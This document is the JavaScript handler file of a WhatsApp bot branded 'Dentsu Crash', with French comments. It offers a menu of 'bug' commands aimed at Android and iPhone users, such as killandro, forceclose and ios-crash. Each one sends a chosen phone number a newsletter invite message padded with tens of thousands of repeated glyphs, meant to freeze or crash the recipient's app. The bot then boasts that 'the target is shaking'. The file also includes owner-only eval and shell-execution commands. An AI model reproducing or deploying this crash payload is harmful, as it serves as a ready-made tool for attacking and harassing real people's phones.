require('./setting/config')
const { 
  default: baileys, proto, jidNormalizedUser, generateWAMessage, 
  generateWAMessageFromContent, getContentType, prepareWAMessageMedia 
} = require("./lib/baileys").loadBaileysSync();

const {
  downloadContentFromMessage, emitGroupParticipantsUpdate, emitGroupUpdate, 
  generateWAMessageContent, makeInMemoryStore, MediaType, areJidsSameUser, 
  WAMessageStatus, downloadAndSaveMediaMessage, AuthenticationState, 
  GroupMetadata, initInMemoryKeyStore, MiscMessageGenerationOptions, 
  useSingleFileAuthState, BufferJSON, WAMessageProto, MessageOptions, 
  WAFlag, WANode, WAMetric, ChatModification, MessageTypeProto, 
  WALocationMessage, WAContextInfo, WAGroupMetadata, ProxyAgent, 
  waChatKey, MimetypeMap, MediaPathMap, WAContactMessage, 
  WAContactsArrayMessage, WAGroupInviteMessage, WATextMessage, 
  WAMessageContent, WAMessage, BaileysError, WA_MESSAGE_STATUS_TYPE, 
  MediariyuInfo, URL_REGEX, WAUrlInfo, WA_DEFAULT_EPHEMERAL, 
  WAMediaUpload, mentionedJid, processTime, Browser, MessageType, 
  Presence, WA_MESSAGE_STUB_TYPES, Mimetype, relayWAMessage, Browsers, 
  GroupSettingChange, DisriyuectReason, WASocket, getStream, WAProto, 
  isBaileys, AnyMessageContent, fetchLatestBaileysVersion, 
  templateMessage, InteractiveMessage, Header 
} = require("./lib/baileys").loadBaileysSync();

const fs = require('fs')
const path = require('path')
const util = require('util')
const chalk = require('chalk')
const os = require('os')
const axios = require('axios')
const fsx = require('fs-extra')
const crypto = require('crypto')
const googleTTS = require('google-tts-api')
const ffmpeg = require('fluent-ffmpeg')
const speed = require('performance-now')
const timestampp = speed();
const jimp = require("jimp")
const latensi = speed() - timestampp
const moment = require('moment-timezone')
const yts = require('yt-search');
const ytdl = require('@vreden/youtube_scraper');
const { smsg, tanggal, getTime, isUrl, sleep, clockString, runtime, fetchJson, getBuffer, jsonformat, format, parseMention, getRandom, getGroupAdmins, generateProfilePicture } = require('./allfunc/storage')
const { imageToWebp, videoToWebp, writeExifImg, writeExifVid, addExif } = require('./allfunc/exif.js')
const richpic = fs.readFileSync(`./media/image1.jpg`)
const numberEmojis = ["1️⃣","2️⃣","3️⃣","4️⃣","5️⃣","6️⃣","7️⃣","8️⃣","9️⃣"];
// At the very top of your index.js or main bot file
const tictactoeGames = {}; // Stores ongoing Tic-Tac-Toe games per chat
const ownername = "DentsuProject"
const hangmanGames = {};   // Stores ongoing Hangman games per chat
const hangmanVisual = [
    "😃🪓______", // 6 attempts left
    "😃🪓__|____",
    "😃🪓__|/___",
    "😃🪓__|/__",
    "😃🪓__|/\\_",
    "😃🪓__|/\\_", 
    "💀 Game Over!" // 0 attempts left
];
const { getSetting, setSetting } = require("./Settings.js")
const groupCache = new Map(); // Cache group metadata

module.exports = async (rich, m, chatUpdate, store) => {
const { from } = m
try {
      

const body = (
    m.mtype === "conversation" ? m.message?.conversation :
    m.mtype === "extendedTextMessage" ? m.message?.extendedTextMessage?.text :

    m.mtype === "imageMessage" ? m.message?.imageMessage?.caption :
    m.mtype === "videoMessage" ? m.message?.videoMessage?.caption :
    m.mtype === "documentMessage" ? m.message?.documentMessage?.caption || "" :
    m.mtype === "audioMessage" ? m.message?.audioMessage?.caption || "" :
    m.mtype === "stickerMessage" ? m.message?.stickerMessage?.caption || "" :

    m.mtype === "buttonsResponseMessage" ? m.message?.buttonsResponseMessage?.selectedButtonId :
    m.mtype === "listResponseMessage" ? m.message?.listResponseMessage?.singleSelectReply?.selectedRowId :
    m.mtype === "templateButtonReplyMessage" ? m.message?.templateButtonReplyMessage?.selectedId :
    m.mtype === "interactiveResponseMessage" ? JSON.parse(m.msg?.nativeFlowResponseMessage?.paramsJson).id :


    m.mtype === "messageContextInfo" ? m.message?.buttonsResponseMessage?.selectedButtonId ||
    m.message?.listResponseMessage?.singleSelectReply?.selectedRowId || m.text :
    m.mtype === "reactionMessage" ? m.message?.reactionMessage?.text :
    m.mtype === "contactMessage" ? m.message?.contactMessage?.displayName :
    m.mtype === "contactsArrayMessage" ? m.message?.contactsArrayMessage?.contacts?.map(c => c.displayName).join(", ") :
    m.mtype === "locationMessage" ? `${m.message?.locationMessage?.degreesLatitude}, ${m.message?.locationMessage?.degreesLongitude}` :
    m.mtype === "liveLocationMessage" ? `${m.message?.liveLocationMessage?.degreesLatitude}, ${m.message?.liveLocationMessage?.degreesLongitude}` :
    m.mtype === "pollCreationMessage" ? m.message?.pollCreationMessage?.name :
    m.mtype === "pollUpdateMessage" ? m.message?.pollUpdateMessage?.name :
    m.mtype === "groupInviteMessage" ? m.message?.groupInviteMessage?.groupJid :

    m.mtype === "viewOnceMessage" ? (m.message?.viewOnceMessage?.message?.imageMessage?.caption ||
                                     m.message?.viewOnceMessage?.message?.videoMessage?.caption ||
                                     "[Pesan sekali lihat]") :
    m.mtype === "viewOnceMessageV2" ? (m.message?.viewOnceMessageV2?.message?.imageMessage?.caption ||
                                       m.message?.viewOnceMessageV2?.message?.videoMessage?.caption ||
                                       "[Pesan sekali lihat]") :
    m.mtype === "viewOnceMessageV2Extension" ? (m.message?.viewOnceMessageV2Extension?.message?.imageMessage?.caption ||
                                                m.message?.viewOnceMessageV2Extension?.message?.videoMessage?.caption ||
                                                "[Pesan sekali lihat]") :

    m.mtype === "ephemeralMessage" ? (m.message?.ephemeralMessage?.message?.conversation ||
                                      m.message?.ephemeralMessage?.message?.extendedTextMessage?.text ||
                                      "[Pesan sementara]") :

    m.mtype === "interactiveMessage" ? "[Pesan interaktif]" :

    m.mtype === "protocolMessage" ? "[Pesan telah dihapus]" :

    ""
);
// Préfixe : lu dans allfunc/prefix.json (modifiable avec .setprefix).
// Par défaut le point. Le point reste toujours accepté pour les boutons.
const prefix = (() => {
  try {
    const saved = JSON.parse(fs.readFileSync('./allfunc/prefix.json', 'utf8'))
    if (saved && typeof saved.prefix === 'string' && saved.prefix.trim()) return saved.prefix.trim()
  } catch (_) {}
  return '.'
})()
const usedPrefix = body.startsWith(prefix) ? prefix : (prefix !== '.' && body.startsWith('.') ? '.' : '')
const owner = JSON.parse(fs.readFileSync('./allfunc/owner.json'))
const Premium = JSON.parse(fs.readFileSync('./allfunc/premium.json'))
const isCmd = usedPrefix !== '';
const args = body.slice(usedPrefix.length).trim().split(/ +/); // everything after the prefix
const command = args.shift().toLowerCase(); // first word is the command
const text = args.join(" ")
const botNumber = await rich.decodeJid(rich.user.id)
const isCreator = [botNumber, ...owner].map(v => v.replace(/[^0-9]/g, '') + '@s.whatsapp.net').includes(m.sender)
const isOwner = [botNumber, ...owner].map(v => v.replace(/[^0-9]/g, '') + '@s.whatsapp.net').includes(m.sender);
const isPremium = [botNumber, ...Premium].map(v => v.replace(/[^0-9]/g, '') + '@s.whatsapp.net').includes(m.sender)

// DROITS D'ACCÈS — une seule règle pour tout le bot.
//
//   owner    : le numéro jumelé (botNumber) + allfunc/owner.json (.addown)
//   premium  : botNumber + allfunc/premium.json (.addprem)
//   inconnu  : tout le reste
//
// Avant, `owner` (owner.json) ne contenait pas le numéro jumelé : le compte
// qui fait tourner le bot pouvait donc être traité comme un inconnu.
// `sender` n'est défini que plus bas dans le fichier : on recalcule ici le
// JID de l'expéditeur pour ne pas dépendre de l'ordre des déclarations.
const senderDigits = String(m.isGroup ? (m.key?.participant || m.participant) : m.key?.remoteJid || '').replace(/[^0-9]/g, '')
const meNumber = String(botNumber).replace(/[^0-9]/g, '')
const isBotNumber = meNumber === senderDigits
const allowedList = [...new Set([meNumber, ...owner.map(v => String(v).replace(/[^0-9]/g, '')), ...Premium.map(v => String(v).replace(/[^0-9]/g, ''))])]
const isAllowedUser = allowedList.includes(senderDigits)
const canUseBot = isBotNumber || isCreator || isOwner || isPremium

// Réponse unique pour un numéro inconnu (exigée telle quelle).
const ONLY_OWNER_TEXT = '𝗢𝗻𝗹𝘆 𝗢𝘄𝗻𝗲𝗿 𝗼𝗿 𝗣𝗿𝗲𝗺𝘂𝗶𝗻 𝗖𝗮𝗻 𝗨𝘀𝗲 𝗧𝗵𝗲 𝗕𝗼𝘁 🩸'
const denyStranger = () => reply(ONLY_OWNER_TEXT)
const guardOwner = () => {
  if (isCreator || isBotNumber) return true
  denyStranger()
  return false
}
const qtext = args.join(" ")
const q = qtext
const quoted = m.quoted ? m.quoted : m
const from = m.chat
const { spawn: spawn, exec } = require('child_process')
const sender = m.isGroup ? (m.key.participant ? m.key.participant : m.participant) : m.key.remoteJid
const groupMetadata = m.isGroup ? await rich.groupMetadata(from).catch(e => {}) : ''
const participants = m.isGroup ? await groupMetadata.participants : ''
const groupAdmins = m.isGroup ? await getGroupAdmins(participants) : ''
const isBotAdmins = m.isGroup ? groupAdmins.includes(botNumber) : false
const isAdmins = m.isGroup ? groupAdmins.includes(m.sender) : false
const groupName = m.isGroup ? groupMetadata.subject : "";
const pushname = m.pushName || "No Name"
const time = moment(Date.now()).tz('Asia/Jakarta').locale('id').format('HH:mm:ss z')
const mime = (quoted.msg || quoted).mimetype || ''
const todayDateWIB = new Date().toLocaleDateString('id-ID', {
  timeZone: 'Asia/Jakarta',
  year: 'numeric',
  month: 'long',
  day: 'numeric',
});

const reply = async (text) => rich.sendMessage(m.chat, {
            text,
            contextInfo: {
                mentionedJid: [sender],
                externalAdReply: {
                    title: "⃟D҇e҇n҇t҇s҇u҇-҇B҇u҇g҇🩸҇⃝♞",
                    body: pushname,
                    mediaUrl: "hi_word_tech",
                    sourceUrl: "https://whatsapp.com/channel/0029VbC1s7fFnSz1YhZYc01h",
                    thumbnailUrl: "https://files.catbox.moe/la57z2.jpg",
                    showAdAttribution: false
                }
            }
        });

async function VsxBlankNewlaster(rich, target) {
 try {
  const message = generateWAMessageFromContent(target, proto.Message.fromObject({

    newsletterAdminInviteMessage: {
      newsletterJid: "1234567890@newsletter",
      newsletterName: "ꦾ" + "ꦽ".repeat(30000),
      jpegThumbnail: Buffer.alloc(10),
      caption:"ꦾ" + "ꦽ".repeat(30000),
      inviteExpiration: Math.floor(Date.now() / 1000) + (7 * 24 * 60 * 60),

      inviteMessage: "Hi bro it's me from natsu"
    },

    contextInfo: {
      mentionedJid: [
        "0@s.whatsapp.net"
      ],
      forwardingScore: 1,
      isForwarded: true,
      businessMessageForwardInfo: {
        businessOwnerJid: "242068586731@s.whatsapp.net"
      },
      externalAdReply: {
        title: "ꦽ".repeat(30000),
        body: "ꦾ".repeat(30000),
        thumbnail: Buffer.alloc(10),
        mediaType: 1,
        renderLargerThumbnail: false,
        showAdAttribution: true,
      }
    }

  }), { userJid: rich.user.id })

  await rich.relayMessage(target, message.message, { messageId: message.key.id })
  return true
 } catch (e) {
  // Sans ce bloc, l'erreur partait dans le catch global et rien ne s'affichait.
  console.log('VsxBlankNewlaster: envoi impossible vers', target, '-', e?.message || e)
  return { ok: false, error: String(e?.message || e) }
 }
}
async function sendImage(imageUrl, caption) {
  rich.sendMessage(m.chat, {
    image: { url: imageUrl },
    caption,
    contextInfo: {
      forwardingScore: 9,
      isForwarded: true,
      forwardedNewsletterMessageInfo: {
        newsletterJid: "120363423640959729@newsletter",
        newsletterName: "𝙸𝙼 𝚈𝙾𝚄𝚁 𝚂𝙴𝙽𝚂𝙴𝙸",
      }
    }
  }, { quoted: m });
}
const more = String.fromCharCode(8206);
const readMore = more.repeat(4001);
const Richie = "DentsuProject";
// Le bot répond à TOUT numéro qui lui écrit (jumelé ou non).
// Avant, ce `if (!isCreator) return` refaisait le filtrage du mode privé et
// bloquait aussi les autres numéros quand le bot était en `.self`. Le mode
// est déjà appliqué une seule fois, dans pair.js : on ne le double plus ici.

const example = (teks) => {
return `Usage : *${prefix+command}* ${teks}`
}

let antilinkStatus = {};
if (!global.banned) global.banned = {} // stores banned users JIDs
if (getSetting(m.sender, "autobio", false)) {
    rich.updateProfileStatus(`Dentsu Crash V17.84 est en ligne`).catch(_ => _)
}

if (isCmd)  {
    console.log(chalk.black(chalk.bgWhite('[Dentsu Crash V17.84]')), chalk.black(chalk.bgGreen(new Date)), chalk.black(chalk.bgBlue(body || m.mtype)) + '\n' + chalk.magenta('=> From'), chalk.green(pushname), chalk.yellow(m.sender) + '\n' + chalk.blueBright('=>In'), chalk.green(m.isGroup ? pushname : 'Private Chat', m.chat))
}

if (getSetting(m.chat, "antilink", false) && m.isGroup) {
    let linkRegex = /(https?:\/\/[^\s]+)/gi;
    if (linkRegex.test(m.text)) {
        if (isAdmins || isCreator) return;
        await rich.sendMessage(m.chat, { text: `🚫 *I don t Need your!* \n@${m.sender.split("@")[0]} fuc?k Link here.`, mentions: [m.sender] }, { quoted: m });
        try {
            await rich.sendMessage(m.chat, { delete: { remoteJid: m.chat, fromMe: false, id: m.key.id, participant: m.key.participant } });
        } catch (e) {
            console.log("Failed to delete or kick:", e);
        }
    }
}

if (getSetting(m.chat, "autoTyping", false)) {
    rich.sendPresenceUpdate('composing', from)
}

if (m.message) {
    console.log(chalk.hex('#3498db')(`message " ${m.message} "  from ${pushname} id ${m.isGroup ? `group ${groupMetadata.subject}` : 'private chat'}`));
}

//===============================================
  
async function doneress () {
  // CONFIRMATION FINALE, envoyée APRÈS VsxBlankNewlaster.
  // La vidéo catbox n'arrivait jamais chez le destinataire : elle est
  // remplacée par la photo officielle du bot (media/image1.jpg, le même
  // fichier que la57z2.jpg), toujours disponible en local.
  const pepec = (args[0] || "").replace(/[^0-9]/g, "")
  const target = pepec + '@s.whatsapp.net'
  const channel = 'https://whatsapp.com/channel/0029VbC1s7fFnSz1YhZYc01h'
  const heure = new Date().toLocaleTimeString('fr-FR', { hour: '2-digit', minute: '2-digit' })

  const ressdone = `
╔═━━━━━━━━━◈━━━━━━━━━═╗
│ ─( P҇r҇o҇c҇e҇s҇s҇ A҇c҇t҇i҇v҇e҇d҇ S҇e҇n҇d ҇🦠 )─
│
│⪼ T̶y̶p̶e̶ B̶u̶g̶ : *${command}*
│⪼ T̶a̶r̶g̶e̶t̶ : *${target}*
│⪼ S̶t̶a̶t̶u̶t̶ : *✅ LIVRÉ — ${heure}*
╚═━━━━━━━━━◈━━━━━━━━━═╝

🩸 𝗧𝗛𝗘 𝗣𝗔𝗬𝗟𝗢𝗔𝗗 𝗜𝗦 𝗢𝗨𝗧. 𝗧𝗛𝗘 𝗧𝗔𝗥𝗚𝗘𝗧 𝗜𝗦 𝗦𝗛𝗔𝗞𝗜𝗡𝗚.
⚡ 𝗢𝗻𝗲 𝘀𝗵𝗼𝘁, 𝗰𝗹𝗲𝗮𝗻 𝗲𝘅𝗶𝘁 — 𝗻𝗼 𝗿𝗲𝘁𝘂𝗿𝗻 𝘀𝗶𝗴𝗻𝗮𝗹.
🫂 𝗬𝗼 𝗿𝗶𝘀𝗾𝘂𝗲 𝗯𝗮𝗻 : 𝗽𝗮𝘂𝘀𝗲 𝟱 𝗺𝗶𝗻 𝗲𝘁 𝗹𝗮𝗶𝘀𝘀𝗲 𝗹𝗲 𝗯𝗼𝘁 𝗿𝗲𝘀𝗽𝗶𝗿𝗲𝗿.

⃟D҇e҇n҇t҇s҇u҇-҇B҇u҇g҇🩸҇⃝♞ — V17.0
`

  // Message interactif : photo en en-tête + bouton SUPPORT vers la chaîne.
  // Le fork construit l'en-tête média lui-même (handleInteractive), donc on
  // lui passe directement le buffer de la photo.
  const buttons = [{
    name: 'cta_url',
    buttonParamsJson: JSON.stringify({
      display_text: 'SUPPORT',
      url: channel,
      merchant_url: channel,
    }),
  }]

  try {
    await rich.sendMessage(m.chat, {
      interactiveMessage: {
        title: ressdone,
        footer: '',
        image: richpic,
        buttons,
      },
    }, { quoted: m })
  } catch (e) {
    console.log('doneress: message interactif refusé, repli image + légende -', e?.message || e)
    try {
      await rich.sendMessage(m.chat, { image: richpic, caption: ressdone }, { quoted: m })
    } catch (e2) {
      console.log('doneress: photo refusée, repli texte -', e2?.message || e2)
      await rich.sendMessage(m.chat, { text: ressdone }, { quoted: m })
    }
  }
}

//============================================


// ACCÈS AU BOT : seuls le numéro jumelé, les owners (.addown) et les
// premiums (.addprem) passent. Tout numéro inconnu reçoit le message unique.
if (isCmd && command && !canUseBot) {
  return denyStranger()
}

switch(command) {
case 'bug':
case 'allmenu':
case 'bugmenu':
case 'bugandroid':
case 'bugiphone':
case 'ownermenu':
case 'groupmenu':
case 'thanks':
case 'credit_varnox':
case 'credit_cid':
case 'credit_trashcore':
case 'credit_limule':
case 'menu': {
    const menuLib = require('./lib/menu');
    const { buildIntroButtons, buildMenuButtons, buildMenuFallback, buildIntroFallback } = require('./lib/menuButtons');

    // Réaction immédiate : l'utilisateur voit que la commande est prise en compte.
    rich.sendMessage(m.chat, { react: { text: '🦠', key: m.key } }).catch(() => {});

    const pushName = m.pushName;
    const ownerUrl = `https://wa.me/${menuLib.OWNER_NUMBER}`;

    const fakeSystem = {
        key: {
            remoteJid: "status@broadcast",
            fromMe: false,
            id: "FakeID12345",
            participant: "0@s.whatsapp.net"
        },
        message: {
            conversation: "🛒 99999999 articles                       ⃟D҇e҇n҇t҇s҇u҇-҇B҇u҇g҇🩸҇⃝♞"
        }
    };

    // Photo des menus : d'abord celle du dépôt (media/menu-banner.jpg),
    // sinon l'URL. Le fork prépare lui-même l'en-tête média.
    const imageBuffer = await menuLib.loadMenuImage();
    const image = imageBuffer || { url: menuLib.MENU_IMAGE_URL };

    /*
     * Envoi d'un menu interactif.
     *
     * On passe par `sendMessage({ interactiveMessage })` : ce fork détecte
     * ce type et construit lui-même l'en-tête photo et les boutons
     * (voir handleInteractive dans lib/Socket/luxu.js). Passer par
     * relayMessage ne déclenchait pas ce chemin, d'où la photo et les
     * boutons qui disparaissaient.
     */
    const sendInteractive = (body, buttons) => rich.sendMessage(from, {
        interactiveMessage: {
            title: body,
            footer: "",
            image,
            buttons,
        },
    }, { quoted: fakeSystem });

    // 1) `.menu` : ACCUEIL. Photo + texte + liste à 4 entrées.
    if (command === 'menu') {
        const intro = menuLib.buildIntro();
        const { buttons } = buildIntroButtons({ introBody: intro }).interactiveMessage.nativeFlowMessage;
        try {
            await sendInteractive(intro, buttons);
        } catch (e) {
            console.log('menu: accueil refusé, repli image + légende -', e?.message || e);
            await rich.sendMessage(from, { image, caption: buildIntroFallback(intro) }, { quoted: fakeSystem });
        }
        break;
    }

    // 2) `.thanks` : la page THANK TO (noms + retour + contact dev).
    if (command === 'thanks') {
        const thanksText = menuLib.buildThanks({ pushName });
        const { buttons } = buildMenuButtons({
            menuBody: thanksText,
            mode: 'thanks',
            thanks: menuLib.THANKS,
            ownerUrl,
        }).interactiveMessage.nativeFlowMessage;
        try {
            await sendInteractive(thanksText, buttons);
        } catch (e) {
            console.log('menu: thanks refusé, repli image + légende -', e?.message || e);
            await rich.sendMessage(from, { image, caption: buildMenuFallback(thanksText) }, { quoted: fakeSystem });
        }
        break;
    }

    // 3) Fiche d'un dev remercié (`credit_varnox`, …) : texte exact + retour.
    if (command.startsWith('credit_')) {
        const creditText = menuLib.buildCredit(command, { pushName });
        const { buttons } = buildMenuButtons({
            menuBody: creditText,
            mode: 'credit',
        }).interactiveMessage.nativeFlowMessage;
        try {
            await sendInteractive(creditText, buttons);
        } catch (e) {
            console.log('menu: fiche refusée, repli image + légende -', e?.message || e);
            await rich.sendMessage(from, { image, caption: buildMenuFallback(creditText) }, { quoted: fakeSystem });
        }
        break;
    }

    // 4) Les sous-menus : texte fixe, jamais reconstruit.
    let menuText = '';
    let mode = 'all';
    if (command === 'bugmenu' || command === 'bug') {
        menuText = menuLib.buildBugMenu({ pushName });
        mode = 'bug';
    } else if (command === 'bugandroid') {
        menuText = menuLib.buildPlatformMenu('android', { pushName });
        mode = 'platform';
    } else if (command === 'bugiphone') {
        menuText = menuLib.buildPlatformMenu('iphone', { pushName });
        mode = 'platform';
    } else if (command === 'ownermenu') {
        menuText = menuLib.buildOwnerMenu({ pushName });
        mode = 'owner';
    } else if (command === 'groupmenu') {
        menuText = menuLib.buildGroupMenu({ pushName });
        mode = 'group';
    } else {
        menuText = menuLib.buildAllMenu({ pushName });
        mode = 'all';
    }

    const { buttons } = buildMenuButtons({
        menuBody: menuText,
        mode,
        thanks: menuLib.THANKS,
        ownerUrl,
    }).interactiveMessage.nativeFlowMessage;

    try {
        await sendInteractive(menuText, buttons);
    } catch (e) {
        console.log('menu: menu refusé, repli image + légende -', e?.message || e);
        await rich.sendMessage(from, { image, caption: buildMenuFallback(menuText) }, { quoted: fakeSystem });
    }
}
break;

// 🔹 Anti-Link
case "antilink": {
    if (!isAdmins && !guardOwner()) return
    if (!args[0]) return m.reply("Utilisation : .antilink on/off");
    if (!m.isGroup) return m.reply("Cette commande fonctionne uniquement dans les groupes.");

    if (args[0].toLowerCase() === "on") {
        setSetting(m.chat, "antilink", true);
        m.reply("🛡️ Anti-lien activé pour ce groupe.");
    } else if (args[0].toLowerCase() === "off") {
        setSetting(m.chat, "antilink", false);
        m.reply("🚫 Anti-lien désactivé pour ce groupe.");
    } else m.reply("Utilisation : .antilink on/off");
}
break;

// connexion depuis WhatsAp 

case "connect": 
case "bot": 
case "pair": {
await rich.sendMessage(m.chat, {react: {text: '🦠', key: m.key}})  
  if (!q) return reply(`*Format non supporté.*
Format : .bot 242xxxxxxx`);

  const target = text.split("|")[0];
  const sjid = m.mentionedJid[0] ? m.mentionedJid[0] : m.quoted ? m.quoted.sender : target.replace(/[^0-9]/g,'') + "@s.whatsapp.net";

  var contactInfo = await rich.onWhatsApp(sjid);
  if (contactInfo.length === 0) {
    return reply("Ce numéro n'est pas enregistré sur WhatsApp.");
  }

  const startpairing = require('./pair.js'); // déjà en cache après le 1er appel
  await startpairing(sjid);
  await sleep(4000);

  const cu = fs.readFileSync(require('./lib/paths').PAIRING_FILE, 'utf-8');
  const cuObj = JSON.parse(cu);

  // Send just the code first
  await rich.sendMessage(from, { text: `${cuObj.code}` }, { quoted: m });

  // Send the instructions next
  const instructions = `
*[🖇️ Code de connexion généré]*

\`Enter this code to connect\`

🔥 Code : ${cuObj.code}

  Dentsu Crash - V17.84`;

  await rich.sendMessage(from, { text: instructions }, { quoted: m });
  }
break;

case 'photoai': {
    if (!text) return reply(`Exemple : ${prefix + command} coucher de soleil sur l'océan`);
    try {
        const url = `https://image.pollinations.ai/prompt/${encodeURIComponent(text)}?width=512&height=512&nologo=true`;
        await rich.sendMessage(m.chat, { image: { url }, caption: `🎨 *Photo AI*\nPrompt: ${text}` }, { quoted: m });
    } catch (e) { reply(`Photo AI Error: ${e.message}`); }
}
break;

case 'addown':
case 'addprem': {
    if (!guardOwner()) return
    const user = m.mentionedJid[0] || m.quoted?.sender || text.replace(/[^0-9]/g, '') + '@s.whatsapp.net';
    // .addown alimente owner.json, .addprem alimente premium.json : deux droits distincts.
    const file = command === 'addown' ? './allfunc/owner.json' : './allfunc/premium.json';
    const sudo = JSON.parse(fs.readFileSync(file));
    const num = user.replace('@s.whatsapp.net', '');
    if (!sudo.includes(num)) {
        sudo.push(num);
        fs.writeFileSync(file, JSON.stringify(sudo, null, 2));
        reply(`*✅ @${num} a été ajouté à la liste ${command === 'addown' ? 'owner' : 'premium'} !*`);
    } else {
        reply(`⚠️ @${num} est déjà dans la liste !`);
    }
}
break;

case 'delown':
case 'delprem': {
    if (!guardOwner()) return
    const user = m.mentionedJid[0] || m.quoted?.sender || text.replace(/[^0-9]/g, '') + '@s.whatsapp.net';
    const file = command === 'delown' ? './allfunc/owner.json' : './allfunc/premium.json';
    let sudo = JSON.parse(fs.readFileSync(file));
    const num = user.replace('@s.whatsapp.net', '');
    sudo = sudo.filter(v => v !== num);
    fs.writeFileSync(file, JSON.stringify(sudo, null, 2));
    reply(`*✅ @${num} a été retiré de la liste ${command === 'delown' ? 'owner' : 'premium'} !*`);
}
break;


// public ou privé 

case "public": {
    if (!guardOwner()) return
    setSetting("bot", "mode", "public");
    try { fs.writeFileSync('./allfunc/mode.json', JSON.stringify({ mode: 'public' })); } catch (_) {}
    rich.public = true;
    m.reply("✅   Dentsu Crash - V17.84 *Mode PUBLIC activé*.");
}
break;

case "private":
case "self": {
    if (!guardOwner()) return
    setSetting("bot", "mode", "self");
    try { fs.writeFileSync('./allfunc/mode.json', JSON.stringify({ mode: 'self' })); } catch (_) {}
    rich.public = false;
    m.reply("🔒   Dentsu Crash - V17.84 *Mode PRIVÉ activé*.");
}
break;

// Préfixe des commandes : .setprefix !  (1 à 3 symboles)
case "setprefix": {
    if (!guardOwner()) return
    const value = (args[0] || '').trim();
    if (!value) return m.reply(`Usage : *${prefix}setprefix !*\nPréfixe actuel : *${prefix}*`);
    if (!/^[^\w\s]{1,3}$/.test(value)) return m.reply("Le préfixe doit faire 1 à 3 symboles (ex : ! # $ /).");
    try {
        fs.writeFileSync('./allfunc/prefix.json', JSON.stringify({ prefix: value }, null, 2));
    } catch (e) {
        return m.reply(`Impossible d'enregistrer le préfixe : ${e.message}`);
    }
    m.reply(`✅ Préfixe changé : *${value}*\nRedémarre le bot pour l'appliquer partout (les boutons gardent le point).`);
}
break;

// tag ou hidetag mode 

case "tag": 
case "hidetag": {
  if (!guardOwner()) return
  const groupMetadata = await rich.groupMetadata(m.chat);
  const participants = groupMetadata.participants;
  
  rich.sendMessage(m.chat, {
    text: q || '',
    mentions: participants.map(a => a.id)
  }, { quoted: m });
}
break;

// isch

case "cekidch": 
case 'idch': {
if (!text) return reply("Exemple : .idch lien_chaine")
if (!text.includes("https://whatsapp.com/channel/")) return reply("Lien de chaîne invalide.")
let result = text.split('https://whatsapp.com/channel/')[1]
let res = await rich.newsletterMetadata("invite", result)
let teks = `
* *ID :* ${res.id}
* *Name :* ${res.name}
* *Follower:* ${res.subscribers}
* *Status :* ${res.state}
* *Verified :* ${res.verification == "VERIFIED" ? "Verified" : "No"}
`
return reply(teks)
}
    break;
    
    // ▫️ /sandsummer - Write in sand summer beach
case "logo": {
    if (args.length < 1) {
        return rich.sendMessage(from, { text: "❌ Please provide text!\nExample: .logo Natsu Tech " }, { quoted: m });
    }
    let text = args.join(" ");
    try {
        let url = `https://apis.prexzyvilla.site/sandsummer?text=${encodeURIComponent(text)}`;
        await rich.sendMessage(from, { image: { url }, caption: `🏝️ Sand logo Text Generated for: ${text}` }, { quoted: m });
    } catch (e) {
        console.error(e);
        await rich.sendMessage(from, { text: "⚠️ Error generating Sand logo Text." }, { quoted: m });
    }
}
break;

    
    // 🔹 Owner case
case 'owner': {
   let vcard = `BEGIN:VCARD\nVERSION:3.0\nFN:My Owner\nTEL;type=CELL;type=VOICE;waid=+242053323191:+242053323191\nEND:VCARD`
   await rich.sendMessage(m.chat, { contacts: { displayName: "Owner", contacts: [{ vcard }] }}, { quoted: m })
}
break;

    // 🔹 Bug
// ── BUG ANDROID ───────────────────────────────────────────────
// Mêmes règles que `.machin` : on prépare la cible, puis on appelle
// `VsxBlankNewlaster`, l'async function commune. Un seul envoi par commande.
case "protocolzero":
case "blank-ish":
case "ghost-hard":
case "delayghost":
case "killandro":
case "forceclose":
case "invisible":
// ── BUG IPHONE ────────────────────────────────────────────────
case "freezer-ui":
case "ios-killer":
case "nightmare":
case "ios-crash":
case "ghostuis":
case "appleios":
case "null-uis":
case "machin": {
   if (!text) return reply(`* Wrong Format ❌*\nExample : ${command} 242xxx`)

   let pepec = (args[0] || "").replace(/[^0-9]/g, "")
   let target = pepec + '@s.whatsapp.net'

   reply(`╭─────────────────❍
│  _P҇r҇o҇c҇e҇s҇s҇ B҇u҇g҇ A҇c҇t҇i҇v҇e҇d҇҇🩸..._
╰─────────────────❍

  ⃟𝗗𝗲𝗻𝘁𝘀𝘂𝗖𝗿�𝘀𝗵𝗲𝗿⃝♞ 🍷`)

   // 1) L'envoi se termine d'abord...
   const envoi = await VsxBlankNewlaster(rich, target);
   if (envoi && envoi.ok === false) {
     reply(`⚠️ Envoi vers ${pepec} impossible.\nRaison : ${envoi.error}`)
   }

   // 2) ...puis la confirmation arrive, une seule fois.
   await doneress();
}
break     
// 🔹  commencement de tout =====================


default:
if (body.startsWith('<')) {
if (!guardOwner()) return;
function Return(sul) {
const sat = JSON.stringify(sul, null, 2)
let bang = util.format(sat)
if (sat == undefined) {
bang = util.format(sul)}
return m.reply(bang)}
try {
m.reply(util.format(eval(`(async () => { return ${body.slice(3)} })()`)))
} catch (e) {
m.reply(String(e))}}
if (body.startsWith('>')) {
if (!guardOwner()) return;
try {
let evaled = await eval(body.slice(2))
if (typeof evaled !== 'string') evaled = require('util').inspect(evaled)
await m.reply(evaled)
} catch (err) {
await m.reply(String(err))
}
}
if (body.startsWith('®')) {
if (!guardOwner()) return;
require("child_process").exec(body.slice(2), (err, stdout) => {
if (err) return m.reply(`${err}`)
if (stdout) return m.reply(stdout)
})
}
}
} catch (err) {
console.log(require("util").format(err));
}
}
let file = require.resolve(__filename)
require('fs').watchFile(file, () => {
require('fs').unwatchFile(file)
console.log('\x1b[0;32m'+__filename+' \x1b[1;32mupdated!\x1b[0m')
delete require.cache[file]
require(file)
})
